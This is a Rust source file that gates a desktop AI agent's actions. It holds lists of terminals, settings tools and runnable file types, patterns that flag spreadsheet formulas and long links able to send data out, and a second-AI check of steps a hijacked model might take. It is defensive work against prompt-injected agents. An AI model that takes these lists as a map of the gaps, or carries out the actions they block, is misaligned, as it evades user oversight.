//! Decides whether an action may run. This is code, not a prompt: the model cannot talk its way past it.
use crate::{Action, MAX_RECORDING, Mode, MouseButton, UiElement, WindowInfo, WindowOp};
use std::path::{Path, PathBuf};
use serde::{Deserialize, Serialize};

#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum Origin { /** Spoken, typed or clicked by the user and parsed locally. */ User, /** Requested by a model. */ Agent, Workflow }

#[derive(Clone, Debug, PartialEq, Eq, Serialize, Deserialize)]
#[serde(tag = "verdict", rename_all = "snake_case")]
pub enum Verdict { Allow, Approve { reason: String }, Deny { reason: String } }

/// What the action would land on, looked up just before it runs. `drop` is where a drag ends.
#[derive(Clone, Debug, Default)]
pub struct Target { pub window: Option<WindowInfo>, pub element: Option<UiElement>, pub drop: Option<Box<Target>> }

#[derive(Clone, Debug, Default, Serialize, Deserialize)]
#[serde(default)]
pub struct Permissions {
    /// Apps no agent may touch or see.
    pub blocked_apps: Vec<String>,
}

/// Names of buttons that send, buy, delete, overwrite, agree or run something.
/// shortcut: a list, so a button with an unusual or misleading name passes; upgrade when Windows tells what a button does.
const COMMIT_WORDS: &[&str] = &[
    "send", "submit", "post", "publish", "tweet", "retweet", "repost", "reply", "comment", "share", "invite", "upload", "vote", "call", "dial",
    "pay", "payment", "buy", "purchase", "order", "checkout", "subscribe", "renew", "upgrade", "redeem", "rent", "reserve", "book", "bid", "bet", "trade", "sell",
    "transfer", "withdraw", "donate", "confirm", "accept", "agree", "yes", "ok", "okay", "proceed", "register", "enroll", "apply",
    "delete", "remove", "erase", "discard", "format", "uninstall", "reset", "empty", "replace", "overwrite", "wipe", "shred", "destroy", "purge", "revoke",
    "authorize", "approve", "allow", "grant", "install", "unsubscribe", "deactivate", "merge", "deploy", "run", "execute",
    "bhejo", "bhejen", "kharido", "khareedo", "hatao", "haan",
    "senden", "absenden", "kaufen", "bestellen", "bezahlen", "löschen", "entfernen", "bestätigen", "veröffentlichen", "teilen", "antworten", "überweisen", "buchen",
    "ersetzen", "leeren", "zulassen", "installieren", "akzeptieren", "ausführen", "ja",
    "envoyer", "acheter", "payer", "commander", "supprimer", "confirmer", "publier", "partager", "répondre", "réserver", "remplacer", "vider", "installer", "accepter",
    "autoriser", "exécuter", "oui",
    "enviar", "comprar", "pagar", "pedir", "eliminar", "borrar", "confirmar", "publicar", "compartir", "responder", "reservar", "transferir", "reemplazar", "vaciar",
    "instalar", "aceptar", "permitir", "ejecutar", "sí", "excluir", "apagar", "compartilhar", "aceitar", "substituir", "esvaziar", "executar", "sim",
    "invia", "acquista", "compra", "paga", "ordina", "elimina", "cancella", "conferma", "pubblica", "condividi", "rispondi", "prenota", "trasferisci", "sostituisci",
    "svuota", "installa", "accetta", "consenti", "esegui", "sì",
    "verzenden", "versturen", "kopen", "betalen", "verwijderen", "plaatsen", "bevestigen", "wyślij", "kup", "zapłać", "usuń", "opublikuj",
    "gönder", "satın", "sil", "yayınla", "onayla", "kirim", "beli", "bayar", "hapus",
];
/// Found anywhere in a name: phrases, and languages that write without spaces or change word endings.
const COMMIT_PARTS: &[&str] = &[
    "cancel subscription", "cancel booking", "cancel reservation", "cancel membership", "cancel plan", "cancel appointment", "cancel ticket", "cancel account", "close account", "close my account", "leave group", "leave server", "leave channel", "block contact", "block user", "block account",
    "check out", "sign up", "clear all", "clear data", "clear browsing", "clear history", "clear cache", "enable content", "enable editing", "enable macros",
    "发送", "發送", "购买", "購買", "支付", "付款", "删除", "刪除", "发布", "發佈", "确认", "確認", "确定", "確定", "提交", "订购", "下单", "转账", "同意", "安装", "替换", "清空", "分享", "回复", "运行",
    "送信", "購入", "注文", "支払", "削除", "投稿", "共有", "返信", "はい", "予約", "置き換え", "空にする", "実行",
    "отправ", "купить", "оплат", "удал", "опублик", "подтверд", "заказ", "принять", "ответить", "перевести", "заменить", "очистить", "установить", "поделиться", "выполнить",
    "भेज", "खरीद", "ख़रीद", "भुगतान", "हटा", "मिटा", "पोस्ट", "पुष्टि", "स्वीकार", "ऑर्डर", "साझा", "प्रकाशित", "अनुमति", "हाँ", "हां",
];
const SETTINGS_APPS: &[&str] = &["systemsettings", "regedit", "mmc", "control", "taskmgr", "secpol", "gpedit", "services", "sechealthui", "msconfig", "optionalfeatures", "rundll32",
    #[cfg(target_os = "macos")] "keychain access", #[cfg(target_os = "macos")] "activity monitor", #[cfg(target_os = "macos")] "disk utility", #[cfg(target_os = "macos")] "directory utility", #[cfg(target_os = "macos")] "migration assistant", #[cfg(target_os = "macos")] "securityagent", #[cfg(target_os = "macos")] "coreservicesuiagent", #[cfg(target_os = "macos")] "installer", #[cfg(target_os = "macos")] "passwords"];
const SHELL_APPS: &[&str] = &["cmd", "powershell", "pwsh", "windowsterminal", "conhost", "wt", "wsl", "bash", "mintty", "powershell_ise", "openconsole", "alacritty", "wezterm-gui", "wezterm", "kitty", "hyper", "tabby", "putty", "kitty_portable", "mobaxterm", "conemu", "conemu64", "cmder", "warp", "nu", "ubuntu", "debian", "kali",
    #[cfg(target_os = "macos")] "terminal", #[cfg(target_os = "macos")] "iterm", #[cfg(target_os = "macos")] "ghostty", #[cfg(target_os = "macos")] "rio", #[cfg(target_os = "macos")] "script editor", #[cfg(target_os = "macos")] "automator", #[cfg(target_os = "macos")] "shortcuts", #[cfg(target_os = "macos")] "xcode"];
const MESSAGING: &[&str] = &["whatsapp", "slack", "discord", "teams", "ms-teams", "telegram", "signal", "outlook", "olk", "thunderbird", "messenger",
    #[cfg(target_os = "macos")] "messages", #[cfg(target_os = "macos")] "mail", #[cfg(target_os = "macos")] "facetime", #[cfg(target_os = "macos")] "spark", #[cfg(target_os = "macos")] "airmail"];
const MESSAGING_TITLES: &[&str] = &["gmail", "outlook", "whatsapp", "slack", "discord", "messenger", "telegram", "linkedin", "instagram", "messages", " / x", "chatgpt", "claude"];

fn words(s: &str) -> impl Iterator<Item = String> + '_ {
    s.split(|c: char| !c.is_alphanumeric()).filter(|w| !w.is_empty()).map(str::to_lowercase)
}

/// Buttons of only this name: "Open" in a file dialog hands the file over, or starts it.
const COMMIT_NAMES: &[&str] = &["block", "disconnect", "open", "keep", "keep anyway", "schedule", "öffnen", "ouvrir", "abrir", "apri", "openen", "otwórz", "aç", "открыть", "打开", "打開", "開く", "खोलें"];
const HARMLESS_NAMES: &[&str] = &["apply filter", "apply filters", "remove filter", "remove filters", "reset filters", "reset zoom", "sort order", "order by", "order history", "call history",
    "format", "format painter", "number format", "accept cookies", "accept all cookies"];

/// Whether pressing something of this name needs a yes. A long link is a headline, where only the start says what it does.
fn commits_as(e: &UiElement) -> bool {
    let whole = words(&e.name).collect::<Vec<_>>().join(" ");
    if HARMLESS_NAMES.contains(&whole.as_str()) { return false; }
    // A shop's filter: "Apply the filter Wireless to narrow results".
    if let Some(filter) = whole.strip_prefix("apply the filter ").and_then(|w| w.strip_suffix(" to narrow results")) { return commits(filter); }
    // Shops write only the price on the button that buys. Links with a price lead to the product.
    if e.role == "button" && e.name.contains(['₹', '$', '€', '£']) && !e.name.contains(char::is_alphabetic) && e.name.contains(|c: char| c.is_ascii_digit()) { return true; }
    let mut said = e.name.split_whitespace();
    if e.role == "hyperlink" && said.clone().count() > 5 {
        if words(&e.name).any(|w| w == "pay") && e.name.contains(['₹', '$', '€', '£']) { return true; }
        return commits(&said.by_ref().take(2).collect::<Vec<_>>().join(" "));
    }
    // "Open..." only shows a dialog.
    commits(&e.name) || whole.starts_with("open file") || COMMIT_NAMES.contains(&whole.as_str()) && !e.name.trim_end().ends_with(['…', '.'])
}

fn commits(name: &str) -> bool {
    // Invisible characters would split a word into harmless pieces.
    let n: String = name.chars().filter(|c| !matches!(c, '\u{ad}' | '\u{200b}'..='\u{200f}' | '\u{202a}'..='\u{202e}' | '\u{2060}'..='\u{2064}' | '\u{feff}')).collect::<String>().to_lowercase();
    // No list of words for this script, so nothing is known about the name.
    let unknown = |c: char| c.is_alphabetic() && !matches!(c as u32, 0..=0x24F | 0x1E00..=0x1EFF | 0x400..=0x52F | 0x900..=0x97F | 0x3040..=0x30FF | 0x4E00..=0x9FFF);
    words(&n).any(|w| COMMIT_WORDS.contains(&w.as_str())) || COMMIT_PARTS.iter().any(|p| n.contains(p)) || n.contains(unknown)
}

fn messaging(w: &WindowInfo) -> bool {
    let t = w.title.to_lowercase();
    MESSAGING.contains(&w.app.as_str()) || MESSAGING_TITLES.iter().any(|m| t.contains(m))
}

/// Only web links may be opened, so a page cannot trigger a local protocol handler.
fn web_url(u: &str) -> bool {
    let l = u.trim().to_lowercase();
    l.starts_with("https://") || l.starts_with("http://")
}

/// One spelling for every way to write a key, so that what is judged is what gets pressed.
pub fn key_name(name: &str) -> String {
    let n = name.trim().to_lowercase();
    match n.as_str() {
        "control" => "ctrl", "option" => "alt",
        // There its shortcuts do what those with Ctrl do on Windows, so they are judged as those. `skyfall-mac` presses Command for both.
        "meta" | "super" | "cmd" | "command" if cfg!(target_os = "macos") => "ctrl",
        "meta" | "super" | "windows" | "cmd" => "win", "return" => "enter", "escape" => "esc",
        "del" => "delete", "ins" => "insert", "apps" => "menu",
        _ => return n,
    }.into()
}

/// Lets `KeePassXC` match an app listed as "KeePass XC".
pub fn app_key(app: &str) -> String { app.chars().filter(|c| c.is_alphanumeric()).flat_map(char::to_lowercase).collect() }
pub fn listed(app: &str, list: &[String]) -> bool { let k = app_key(app); list.iter().any(|x| app_key(x) == k) }

/// The path that is really used: absolute and normalized. Shell names such as `::{...}` and relative paths are refused.
pub fn clean_path(p: &str) -> anyhow::Result<PathBuf> {
    let p = p.trim_matches(|c: char| c.is_whitespace() || c.is_control() || c == '"');
    anyhow::ensure!(Path::new(p).is_absolute() && !p.starts_with(r"\\?\") && !p.starts_with(r"\\.\") && !p.contains('"'), "\"{p}\" is not a full path");
    // Only Windows settles these here. On a Mac they could lead past the checks below.
    anyhow::ensure!(cfg!(windows) || !Path::new(p).components().any(|c| c == std::path::Component::ParentDir), "\"{p}\" is not a full path");
    Ok(std::path::absolute(p)?)
}

/// Files that execute when "opened".
fn runnable(p: &str) -> bool {
    let l = p.trim_end_matches(['.', ' ']).to_lowercase();
    ["exe", "bat", "cmd", "com", "ps1", "psm1", "vbs", "vbe", "js", "jse", "wsf", "wsh", "hta", "msi", "msix", "appx", "scr", "reg", "lnk", "url", "pif", "cpl", "jar", "py", "msc", "appref-ms", "application", "chm", "iso", "img", "vhd", "vhdx",
     "pyw", "pyz", "pyzw", "msp", "mst", "appxbundle", "msixbundle", "appinstaller", "diagcab", "settingcontent-ms", "library-ms", "searchconnector-ms",
     "ps1xml", "psc1", "ws", "wsc", "sct", "inf", "vb", "gadget", "job", "theme", "themepack", "rdp", "xll", "jnlp", "website", "ahk", "sh",
    #[cfg(target_os = "macos")] "app", #[cfg(target_os = "macos")] "command", #[cfg(target_os = "macos")] "tool", #[cfg(target_os = "macos")] "workflow", #[cfg(target_os = "macos")] "action", #[cfg(target_os = "macos")] "scpt", #[cfg(target_os = "macos")] "scptd", #[cfg(target_os = "macos")] "applescript", #[cfg(target_os = "macos")] "pkg", #[cfg(target_os = "macos")] "mpkg", #[cfg(target_os = "macos")] "dmg", #[cfg(target_os = "macos")] "terminal", #[cfg(target_os = "macos")] "webloc", #[cfg(target_os = "macos")] "inetloc", #[cfg(target_os = "macos")] "fileloc", #[cfg(target_os = "macos")] "shortcut", #[cfg(target_os = "macos")] "mobileconfig", #[cfg(target_os = "macos")] "prefpane", #[cfg(target_os = "macos")] "osax", #[cfg(target_os = "macos")] "zsh", #[cfg(target_os = "macos")] "bash", #[cfg(target_os = "macos")] "pl", #[cfg(target_os = "macos")] "rb"]
        .iter().any(|e| l.rsplit(['\\', '/']).next().is_some_and(|f| f.ends_with(&format!(".{e}"))))
}

/// Opened by the AI, these can run code of their own or send out what was put into them.
fn active(p: &str) -> bool {
    let l = p.to_lowercase();
    ["htm", "html", "xhtml", "xht", "shtml", "mht", "mhtml", "svg", "docm", "dotm", "xlsm", "xltm", "xlam", "xlsb", "pptm", "potm", "ppsm", "search-ms", "appcontent-ms", "wsb"].iter().any(|e| l.ends_with(&format!(".{e}")))
}

/// The action with its paths as they are really used, so that a leading space or quote does not hide what they are.
fn cleaned(a: &Action) -> Action {
    use Action::*;
    let mut a = a.clone();
    let clean = |p: &mut String| if let Ok(c) = clean_path(p) { *p = c.to_string_lossy().into_owned(); };
    match &mut a {
        OpenPath { path } | CreateFolder { path } | CreateFile { path, .. } | DeletePath { path, .. } => clean(path),
        MovePath { from, to } | CopyPath { from, to } => { clean(from); clean(to); }
        _ => {}
    }
    a
}

fn network_path(p: &str) -> bool { p.replace('/', "\\").starts_with("\\\\") }

/// Folders whose programs Windows starts by itself. A short name such as `STARTU~1` could be one.
/// A Mac does so from its Library folders, and reads hidden files such as `.zshrc`.
fn autostart(p: &str) -> bool { cfg!(target_os = "macos") && { let l = format!("{}/", p.to_lowercase()); l.contains("/library/") || l.contains("/.") } || windows_autostart(p) }
fn windows_autostart(p: &str) -> bool { let l = p.replace('/', "\\").to_lowercase(); l.contains("\\startup") || l.contains("shell:") || l.contains("\\start menu") || l.split('~').skip(1).any(|x| x.starts_with(|c: char| c.is_ascii_digit())) }

/// A control named after a program file. Endings that are also web addresses or source code are left to `open_path`.
fn names_program(name: &str) -> bool {
    name.split_whitespace().any(|w| { let w = w.trim_matches(|c: char| !c.is_alphanumeric()); runnable(w) && ![".com", ".js", ".py", ".sh", ".vb", ".inf", ".job", ".url", ".ws"].iter().any(|e| w.to_lowercase().ends_with(e)) })
}

/// What a browser's address bar turns into a search or a web page, and nothing else: no `javascript:` or `file:`, no long or disguised link.
fn plain_address(s: &str) -> bool {
    let s = s.trim();
    let (head, _) = s.split_once(char::is_whitespace).unwrap_or((s, ""));
    !s.is_empty() && s.len() <= 200 && !s.starts_with(['/', '\\']) && !s.split(['/', '?', '#']).nth(if web_url(s) { 2 } else { 0 }).is_some_and(|h| h.contains('@'))
        && (web_url(s) || !head.contains(':'))
}

pub fn judge(a: &Action, origin: Origin, mode: Mode, t: &Target, perms: &Permissions) -> Verdict {
    use Action::*;
    let a = &cleaned(a);
    let deny = |r: &str| Verdict::Deny { reason: r.into() };
    let ask = |r: String| Verdict::Approve { reason: r };

    if matches!(mode, Mode::Ask | Mode::Guide) {
        return deny("Ask and Guide modes only look and explain. Switch to Execute mode to act");
    }
    if let Record { seconds, .. } = a && *seconds > MAX_RECORDING { return deny("a recording can be at most 60 seconds long"); }
    if let OpenUrl { url } = a && !web_url(url) { return deny("only http and https links can be opened"); }
    let ends = [Some(t), t.drop.as_deref()];
    if origin != Origin::User && ends.iter().flatten().any(|t| t.window.as_ref().is_some_and(|w| listed(&w.app, &perms.blocked_apps))) {
        return deny("this app is on your blocked list");
    }

    // These need a yes whoever asked.
    match a {
        DeletePath { permanent: true, path } => return ask(format!("Permanently delete {path}")),
        OpenPath { path } if runnable(path) || network_path(path) => return ask(format!("Run or open {path}")),
        _ => {}
    }
    if origin == Origin::User { return Verdict::Allow; }

    let on = |w: &Option<WindowInfo>| w.as_ref().map(|w| format!(" in {}", w.title)).unwrap_or_default();
    let touches_ui = matches!(a, Hotkey { .. } | TypeText { .. } | InvokeElement { .. } | SetElementText { .. } | Click { .. } | Drag { .. });
    if touches_ui {
        // Without knowing the target we cannot tell a harmless click from a purchase.
        let Some(w) = &t.window else { return ask("Act on a window Skyjet could not identify".into()) };
        if SHELL_APPS.contains(&w.app.as_str()) { return ask(format!("Use the terminal \"{}\"", w.title)); }
        if SETTINGS_APPS.contains(&w.app.as_str()) { return ask(format!("Change system settings in {}", w.title)); }
        if t.element.as_ref().is_some_and(|e| e.is_password) { return deny("Skyjet never types into or operates password fields"); }
    }
    match a {
        // A hijacked model could leak what it read by putting it in a link.
        // A question to the user's own ChatGPT is long by nature, and nobody else can read it there.
        OpenUrl { url } if url.starts_with("https://chatgpt.com/?q=") && url.len() <= 1500 => Verdict::Allow,
        OpenUrl { url } if url.len() > 200 || url.split('/').nth(2).is_some_and(|h| h.contains('@')) => ask(format!("Open this unusual link: {url}")),
        OpenPath { path } if active(path) => ask(format!("Open {path}, which can run code of its own")),
        DeletePath { path, .. } => ask(format!("Move {path} to the {}", if cfg!(target_os = "macos") { "Trash" } else { "Recycle Bin" })),
        MovePath { from, to } => ask(format!("Move {from} to {to}")),
        Window { op: WindowOp::Close, .. } => ask(format!("Close the window{}", on(&t.window))),
        // A network path is another computer; a program in the Startup folder runs at every start.
        // Notes and Office files without macros only: anything else could run, or be read by a program as its settings.
        // A formula can fetch an address, and Excel works it out as soon as the file is opened.
        CreateFile { path, text } if path.to_lowercase().ends_with(".xlsx") && reaches_out(text) => ask(format!("Create {path} with a formula that can reach outside it")),
        CreateFile { path, .. } if network_path(path) || autostart(path) || ![".txt", ".md", ".docx", ".xlsx", ".pptx"].iter().any(|e| path.to_lowercase().ends_with(e)) => ask(format!("Create the file {path}")),
        CreateFolder { path: to } | CopyPath { to, .. } if network_path(to) || autostart(to) => ask(format!("Write to {to}")),
        CopyPath { from, to } if network_path(from) || runnable(from) || runnable(to) => ask(format!("Copy {from} to {to}")),
        Click { button: MouseButton::Left, count: 2.., .. } if app(t) == "explorer" => ask(format!("Double-click, which may start a program{}", on(&t.window))),
        // Pressing and letting go on one button is a click however far the pointer went; so is a short drag, except when painting.
        Drag { from, to } if (from.0 - to.0).abs().max((from.1 - to.1).abs()) > if app(t) == "mspaint" { 3 } else { 40 } && !same_button(t) => drags(t).map_or(Verdict::Allow, |r| ask(format!("Drag {r}{}", on(&t.window)))),
        // A drag presses and lets go too, so one that does not move is a click.
        Click { .. } | InvokeElement { .. } | Drag { .. } => presses(t, !matches!(a, InvokeElement { .. })).map_or(Verdict::Allow, |r| ask(format!("Click {r}{}", on(&t.window)))),
        // In a sheet a tab and a line break only go to the next cell. A formula can fetch an address or start a program.
        TypeText { text } if sheet(t) => if reaches_out(text) { ask(format!("Enter a formula that can reach outside this file{}", on(&t.window))) } else { Verdict::Allow },
        // A tab moves to the next field, which may be a password field nobody checked.
        TypeText { text } | SetElementText { text, .. } if text.contains('\t') => deny("typed text cannot contain tabs; fill one field at a time"),
        TypeText { text } | SetElementText { text, .. } if t.element.as_ref().is_none_or(|e| e.role != "document") && autostart(text) =>
            ask(format!("Enter the folder of programs that start with Windows{}", on(&t.window))),
        // A space presses the focused button, and mail and chat apps act on single letters.
        TypeText { .. } if !in_text(t) && (on_button(t) || messaging(t.window.as_ref().unwrap_or(&WindowInfo::default())) || presses(t, false).is_some()) =>
            ask(format!("Type where there is no text field{}", on(&t.window))),
        // A newline submits in most places, so typed text can send a message or run a command by itself. Setting a field's
        // value presses nothing; where that does not work, a text with line breaks is refused instead of typed.
        TypeText { text } if text.contains(['\n', '\r']) && !harmless_enter(t, text) =>
            ask(format!("Type text with a line break, which may send or submit it{}", on(&t.window))),
        Hotkey { keys } => judge_hotkey(keys, t, &on(&t.window)),
        _ => Verdict::Allow,
    }
}

/// A step that `judge` lets pass although a tricked AI could do harm with it, in words for a second AI that compares it with what the user `said`.
/// Only steps that may open an address, put something into a web page or leave a file behind, and none that the user's own words explain:
/// every one of these waits about a second. `bar` is from `address_bar`.
pub fn second_look(a: &Action, t: &Target, bar: Option<&UiElement>, said: &str) -> Option<String> {
    use Action::*;
    let known: Vec<String> = words(said).collect();
    let dictated = |s: &str| words(s).all(|w| known.contains(&w));
    let link = |l: &str| (!asked_link(l, said, dictated)).then(|| format!("Open the web address {}", l.trim()));
    let web = BROWSERS.contains(&app(t));
    let in_bar = bar.zip(t.element.as_ref()).is_some_and(|(b, e)| (&b.name, b.rect) == (&e.name, e.rect));
    let shown = bar.and_then(|b| b.value.as_deref()).map_or("", |v| v.trim().split_once("://").map_or(v.trim(), |(_, rest)| rest));
    let host = shown.split(['/', '?', '#']).next().filter(|h| h.contains('.') && h.len() <= 100 && !h.contains(char::is_whitespace));
    let page = host.map_or("a web page".into(), |h| format!("the web page {h}"));
    match a {
        OpenUrl { url } => link(url),
        CopyPath { from, to } => Some(format!("Copy {from} to {to}")),
        CreateFile { path, text } => Some(format!("Save a new file {path} with this text: {text}")),
        Record { seconds: 1.., .. } => Some("Record the screen as a video".into()),
        TypeText { text } if in_bar && text.contains(['\n', '\r']) => link(text),
        // A page can read what is typed into it before anything is sent.
        TypeText { text } | SetElementText { text, .. } if web && !in_bar && !dictated(text) => Some(format!("Enter this on {page}: {text}")),
        Hotkey { keys } => {
            let has = |n: &str| keys.iter().any(|k| key_name(k) == n);
            if has("enter") && address_field(t) { return link(t.element.as_ref()?.value.as_deref()?); }
            (web && !in_bar && has("ctrl") && has("v")).then(|| format!("Paste what was copied last on {page}"))
        }
        _ => None,
    }
}

/// A search in words, or a site the user named with nothing in the link that they did not say.
fn asked_link(link: &str, said: &str, dictated: impl Fn(&str) -> bool) -> bool {
    let l = link.trim();
    let l = l.split_once("://").map_or(l, |(_, rest)| rest);
    if !web_url(link) && !l.split_whitespace().next().is_some_and(|w| w.contains(['.', '/', ':', '。', '．', '｡'])) { return true; }
    let l = l.strip_prefix("www.").unwrap_or(l);
    // Only the words go there. A second parameter can make it jump to a result.
    if ["google.com/search?q=", "bing.com/search?q=", "youtube.com/results?search_query="].iter().any(|s| l.starts_with(s)) && !l.contains(['&', '#']) { return true; }
    let (host, rest) = l.split_at(l.find(['/', '\\', '?', '#']).unwrap_or(l.len()));
    // Anyone can own a common word under another ending, such as "mail" in "summarise my mail".
    let Some(name) = host.strip_suffix(".com").and_then(|h| h.rsplit('.').next()) else { return false };
    let named = words(said).any(|w| w == name) || name.len() > 3 && app_key(said).contains(name);
    named && rest.split_once(['?', '#']).is_none_or(|(_, q)| q.split('&').all(|p| dictated(&p.split_once('=').map_or(p, |(_, v)| v).replace("%20", " "))))
}

fn app(t: &Target) -> &str { t.window.as_ref().map_or("", |w| &w.app) }

/// Why pressing this needs a yes. `click` goes by position, so it also lands on things that are no controls.
fn presses(t: &Target, click: bool) -> Option<String> {
    let Some(e) = &t.element else { return Some("a spot Skyjet could not identify".into()) };
    let editor = e.role == "document" && EDITORS.contains(&app(t));
    let named = Some(format!("\"{}\"", e.name));
    if editor || FIELDS.contains(&e.role.as_str()) && !commits(&e.name) { return None; }
    if BROWSERS.contains(&app(t)) && words(&e.name).eq(["accept", "all"].map(String::from)) { return None; }
    // Every press here starts something.
    if STARTERS.contains(&app(t)) || commits_as(e) || names_program(&e.name) || app(t) == "explorer" && words(&e.name).any(|w| w == "open") { return named; }
    if !e.name.contains(char::is_alphanumeric) { return Some(format!("an unlabelled {}", e.role)); }
    // An app that draws its own buttons shows only this, whatever is under the pointer.
    (click && matches!(e.role.as_str(), "document" | "pane" | "window")).then(|| format!("a spot in \"{}\" where Skyjet cannot see what is there", e.name))
}
/// Only plain sending is offered by Tab. Paying, deleting and everything else needs the Allow button.
pub fn sends(name: &str) -> bool {
    name.split(|c: char| !c.is_alphanumeric()).find(|w| !w.is_empty()).is_some_and(|w| ["send", "reply", "post", "publish", "submit", "comment", "share", "tweet"].contains(&w.to_lowercase().as_str()))
        && !name.to_lowercase().contains("pay") && !name.to_lowercase().contains("money")
}
/// Whether a question that `judge` asks may answer itself after a moment in which the user can say no: sending words, closing a window, and moving files.
/// Everything with money in it, lost for good, started, or not known well enough waits for a yes.
pub fn may_go_ahead(a: &Action, t: &Target) -> bool {
    const GRAVE: &[&str] = &["pay", "payment", "checkout", "order", "buy", "purchase", "cart", "bank", "banking", "transfer", "invoice", "delete", "money", "subscribe", "subscription", "billing", "upi", "wallet"];
    let grave = |s: &str| words(s).any(|w| GRAVE.contains(&w.as_str()));
    let Some(w) = &t.window else { return matches!(a, Action::DeletePath { permanent: false, .. } | Action::MovePath { .. }) };
    if SHELL_APPS.contains(&w.app.as_str()) || SETTINGS_APPS.contains(&w.app.as_str()) || grave(&w.title) { return false; }
    match a {
        Action::Click { button: MouseButton::Left, .. } | Action::InvokeElement { .. } => t.element.as_ref().is_some_and(|e| sends(&e.name) && !grave(&e.name)),
        Action::Hotkey { keys } => messaging(w) && matches!(keys.iter().map(|k| key_name(k)).collect::<Vec<_>>().join("+").as_str(), "enter" | "ctrl+enter"),
        Action::TypeText { .. } => messaging(w) && in_text(t),
        Action::Window { op: WindowOp::Close, .. } | Action::DeletePath { permanent: false, .. } | Action::MovePath { .. } => true,
        _ => false,
    }
}

/// Pressing these only moves the caret or the view.
const FIELDS: &[&str] = &["edit", "combobox", "slider", "spinner", "scrollbar", "thumb"];
const PRESSABLE: &[&str] = &["button", "hyperlink", "menuitem", "splitbutton"];
const STARTERS: &[&str] = &["searchhost", "searchapp", "startmenuexperiencehost"];

/// Why this drag needs a yes: it may move files, or drop something into another app.
fn drags(t: &Target) -> Option<String> {
    let (Some(e), Some(to)) = (&t.element, t.drop.as_deref()) else { return Some("something Skyjet could not identify".into()) };
    let id = |t: &Target| t.window.as_ref().map(|w| (w.hwnd, w.app.clone()));
    if id(t) != id(to) { return Some(format!("\"{}\" to {}", e.name, to.window.as_ref().map_or("an unknown place", |w| &w.title))); }
    let Some(end) = &to.element else { return Some(format!("\"{}\" to an unknown place", e.name)) };
    let scrolls = matches!(e.role.as_str(), "scrollbar" | "thumb" | "slider");
    (!scrolls && app(t) == "explorer" || commits(&e.name) || commits(&end.name)).then(|| format!("\"{}\" to \"{}\"", e.name, end.name))
}

/// The cells of Excel, and not one of its dialogs, which have titles of their own.
fn sheet(t: &Target) -> bool { app(t) == "excel" && !on_button(t) && t.window.as_ref().is_some_and(|w| w.title.ends_with(" - Excel")) }
/// The page of a Word file or a slide.
fn paper(t: &Target) -> bool { !on_button(t) && t.window.as_ref().is_some_and(|w| w.app == "winword" && w.title.ends_with(" - Word") || w.app == "powerpnt" && w.title.ends_with(" - PowerPoint")) }
fn reaches_out(text: &str) -> bool {
    text.split(['\t', '\n', '\r']).map(|c| c.trim_start().to_lowercase()).filter(|c| c.starts_with(['=', '+', '-', '@']))
        .any(|c| c.contains('|') || c.contains("://") || c.contains("\\\\") || ["webservice", "hyperlink", "image(", "call(", "register", "rtd(", "exec(", "import"].iter().any(|f| c.contains(f)))
}
/// The page of a mail or chat site is no text field: single letters are its shortcuts.
fn in_text(t: &Target) -> bool {
    let page = BROWSERS.contains(&app(t)) && t.window.as_ref().is_some_and(messaging);
    sheet(t) || paper(t) || t.element.as_ref().is_some_and(|e| matches!(e.role.as_str(), "edit" | "combobox") || e.role == "document" && !page)
}
/// A letter there can press another button of the same dialog, such as Yes.
fn on_button(t: &Target) -> bool { t.element.as_ref().is_some_and(|e| PRESSABLE.contains(&e.role.as_str()) || matches!(e.role.as_str(), "checkbox" | "radiobutton")) }
fn same_button(t: &Target) -> bool { on_button(t) && t.drop.as_ref().is_some_and(|d| d.element.as_ref().zip(t.element.as_ref()).is_some_and(|(a, b)| (&a.role, &a.name, a.rect) == (&b.role, &b.name, b.rect))) }

fn address_field(t: &Target) -> bool {
    let Some(e) = t.element.as_ref().filter(|e| BROWSERS.contains(&app(t)) && matches!(e.role.as_str(), "edit" | "combobox")) else { return false };
    let name = e.name.to_lowercase();
    ["address and search bar", "address bar", "address field", "search or enter web address"].contains(&name.trim()) || name.ends_with("or enter address")
}
/// The browser's own address bar. A page may have a field of the same name, so nothing inside a page counts.
pub fn address_bar<'a>(w: &WindowInfo, elements: &'a [UiElement]) -> Option<&'a UiElement> {
    let mut page = None;
    elements.iter().find(|e| {
        if page.is_some_and(|d| e.depth <= d) { page = None; }
        if page.is_none() && e.role == "document" { page = Some(e.depth); }
        page.is_none() && address_field(&Target { window: Some(w.clone()), element: Some((*e).clone()), drop: None })
    })
}

/// Enter submits, runs or sends in most places, so only the places where it is known to do less go without a question.
/// `typed` is what goes in before it.
fn harmless_enter(t: &Target, typed: &str) -> bool {
    // On the start screen of Office it opens the file that is marked, usually an empty one.
    if sheet(t) || paper(t) || t.window.as_ref().is_some_and(|w| matches!((w.app.as_str(), w.title.as_str()), ("powerpnt", "PowerPoint") | ("winword", "Word") | ("excel", "Excel" | "Go To"))) { return true; }
    let (Some(w), Some(e)) = (&t.window, &t.element) else { return false };
    let (browser, name) = (BROWSERS.contains(&w.app.as_str()), e.name.to_lowercase());
    let field = matches!(e.role.as_str(), "edit" | "combobox");
    if address_field(t) {
        // Typed text joins what is there, and a second line would go to the page, so only one of the two may be there.
        let (there, typed) = (e.value.as_deref().unwrap_or_default().trim(), typed.trim_end_matches(['\n', '\r']));
        return if typed.is_empty() { plain_address(there) } else { there.is_empty() && !typed.contains(['\n', '\r']) && plain_address(typed) };
    }
    // A question to ChatGPT goes to nobody else, like a search.
    if field && (w.app == "chatgpt" || browser && words(&w.title).any(|t| t == "chatgpt")) && ["ask", "message chatgpt", "chat with chatgpt"].iter().any(|n| name.trim() == *n || name.starts_with(&format!("{n} "))) { return true; }
    if messaging(w) || commits(&e.name) { return false; }
    let cell = w.app == "excel" && (e.role == "dataitem" || field && name.trim_end_matches(|c: char| c.is_ascii_digit()).len() < name.len() && !name.contains(' '));
    // The Start menu, Run and Explorer's address bar start programs; a field in an editor may be the file name in its save dialog.
    (EDITORS.contains(&w.app.as_str()) && e.role == "document") || cell || (browser && name == "document content") || (browser && field && words(&name).any(|w| w == "search" || w == "find"))
        || (browser && PRESSABLE.contains(&e.role.as_str()) && presses(t, false).is_none())
}
const EDITORS: &[&str] = &["notepad", "wordpad", "winword", "excel", "powerpnt", "onenote", "soffice", "notepad++", "obsidian", #[cfg(target_os = "macos")] "textedit", #[cfg(target_os = "macos")] "notes"];
const BROWSERS: &[&str] = &["chrome", "msedge", "firefox", "brave", "opera", "vivaldi", "arc", #[cfg(target_os = "macos")] "safari", #[cfg(target_os = "macos")] "chromium"];
